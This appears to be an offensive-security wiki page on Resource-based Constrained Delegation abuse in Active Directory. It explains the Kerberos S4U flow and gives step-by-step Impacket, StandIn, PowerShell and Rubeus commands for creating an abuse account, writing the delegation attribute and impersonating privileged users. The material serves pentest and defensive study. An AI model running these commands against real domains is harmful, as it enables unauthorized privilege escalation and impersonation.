---
title: Resource-based Constrained Delegation (RBCD)
description: A resource explicitly defines which service identities may delegate users’ identities to it.
categories: [Active Directory]
tags: [Active Directory, Privilege Escalation, Lateral Movement, Kerberos, Kerberos Delegation]
weight: 2
---

## Theory
**Resource-based Constrained Delegation (RBCD)** is similar to constrained delegation, but the trust relationship is defined in reverse. Domain objects define which services are allowed to delegate to it. If an attacker controls an account that can edit this attribute of another object, they would be able to populate it with an account they control, configuring that object for RBCD abuse.

Resource-based constrained delegation authentication flow:
![](/img/rbcd/rbcd.png)

The target service principal’s `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute contains a security descriptor. Its DACL identifies which principals may delegate the objects' identities to services running under that target account. An attacker with sufficient write permissions can add an ACE authorizing a controlled principal’s SID. We call that controlled principal the **abuse account** for the sake of keeping track. The abuse account can be:
- A user account with a **Service Principal Name (SPN)**.
- An account with trailing `$` in the `sAMAccountName` field (e.g. computer accounts).

A common way to fulfill the abuse account requirement is to create a computer account if the Machine Account Quota on the domain is not set to 0. By default, AD domains allows regular users to create up to 10 computer accounts. Alternatively, this requirement may also be fulfilled if any accounts with SPNs are compromised through, for instance, Kerberoasting.

To abuse RBCD, the attacker requests a ticket on behalf of an impersonated account, often of high privilege, to the target account as the abuse account. Like in constrained delegation, this is done in two steps:
1. The abuse account requests **S4U2self** on behalf of impersonated account, obtaining a service ticket for the impersonated account to itself.
2. The abuse account requests **S4U2proxy** to the target account's SPN on behalf of the impersonated user, submitting the service ticket obtained through previous S4U2self request as evidence.

> If the impersonated account is marked sensitive for Kerberos delegation or part of the Protected Users group, the delegation could fail. However, the native Administrator (RID 500) does not benefit from this protection even if it's added to the Protected Users group.

If all goes well, the attacker should obtain a service ticket for the impersonated user to the target SPN. This allows the attacker to access the target service on behalf of the impersonated user, gaining unauthorized access.

## Linux Abuse
To create a computer account from a Linux attacker machine, we may use `addcomputer.py` from Impacket.
> `$ABUSE_ACCNT` must end in `$`.
```bash
addcomputer.py -dc-host "$DC_HOST" -computer-name "$ABUSE_ACCNT" \
"$DOMAIN"/"$WRITER_USER":"$WRITER_PASS"
```
We can use `rbcd.py` from Impacket to edit the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of our target service. We must authenticate with the credentials of the account that has the access rights to edit that attribute.
```bash
rbcd.py -delegate-from "$ABUSE_ACCNT" -delegate-to "$TARGET_ACCNT" -dc-host "$DC_HOST" -action write \
"$DOMAIN"/"$WRITER_USER":"$WRITER_PASS"
```
Next, we request the impersonation service ticket as the abuse account using `getST.py` from Impacket. It automates the process of requesting `S4U2self` then `S4U2proxy` tickets, then stores the service for the impersonated account to the target SPN inside a `.ccache` we can import.
> See [Kerberoasting]({{< relref "/docs/active_directory/movement/kerberos/kerberoast">}}) for acceptable values of `$SRVCLASS`.
```bash
getST.py -spn "$SRVCLASS/$TARGET_FQDN" -impersonate "$IMPERSONATED" -dc-ip "$DC_IP" \
"$DOMAIN"/"$ABUSE_ACCNT":"$ABUSE_PASS"
```

## Windows Abuse
To create a computer account from a domain joined Windows machine, we may run [StandIn](https://github.com/FuzzySecurity/StandIn) under the context of a domain user.
> `$ABUSE_ACCNT` must end in `$`.
```PowerShell
.\StandIn.exe --computer $ABUSE_ACCNT --make
```

We then use PowerShell cmdlet `Set-ADComputer` from the Active Directory module to add the abuse account to the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of our target account.
```PowerShell
Set-ADComputer $TARGET -PrincipalsAllowedToDelegateToAccount $ABUSE_ACCNT
```

Alternatively, we can do the same with `StandIn.exe` by first obtaining the SID of our abuse account and adding that to the target attribute.
```PowerShell
# Obtain the SID of the controlled account with SPN (e.g. Computer account)
StandIn.exe --object samaccountname=$ABUSE_ACCNT

# Add the object to the msDS-AllowedToActOnBehalfOfOtherIdentity of the targeted computer
StandIn.exe --computer "$TARGET" --sid $ABUSE_ACCNT_SID
```

We can now use Rubeus to abuse the RBCD configuration.
```PowerShell
# Compute the aes256 key of our abuse account
Rubeus.exe hash /user:$ABUSE_ACCNT /domain:$DOMAIN /password:$ABUSE_PASS
# Request a TGT for our abuse account
Rubeus.exe asktgt /user:$ABUSE_ACCNT /aes256:$AES_KEY /nowrap
# Request the "impersonation" service ticket using TGT Ticket of the controlled account
Rubeus.exe s4u /nowrap /impersonateuser:$TARGET /msdsspn:"host/$TARGET" /altservice:cifs,ldap `
/domain:"$DOMAIN" /user:$ABUSE_ACCNT /ticket:$B64_TGT
```

## References
- [Presentation: Delegating Kerberos To Bypass Kerberos Delegation Limitation by Charlie Bromberg](https://www.youtube.com/watch?v=byykEId3FUs)
- [Slides for the above talk, where I took the pictures from.](https://docs.google.com/presentation/d/1rAl-XKrkuFjCpExHBGrp5L8ZwtuFFrOygZMapxMp28I/edit)
- [The Hacker Recipes - RBCD](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd)
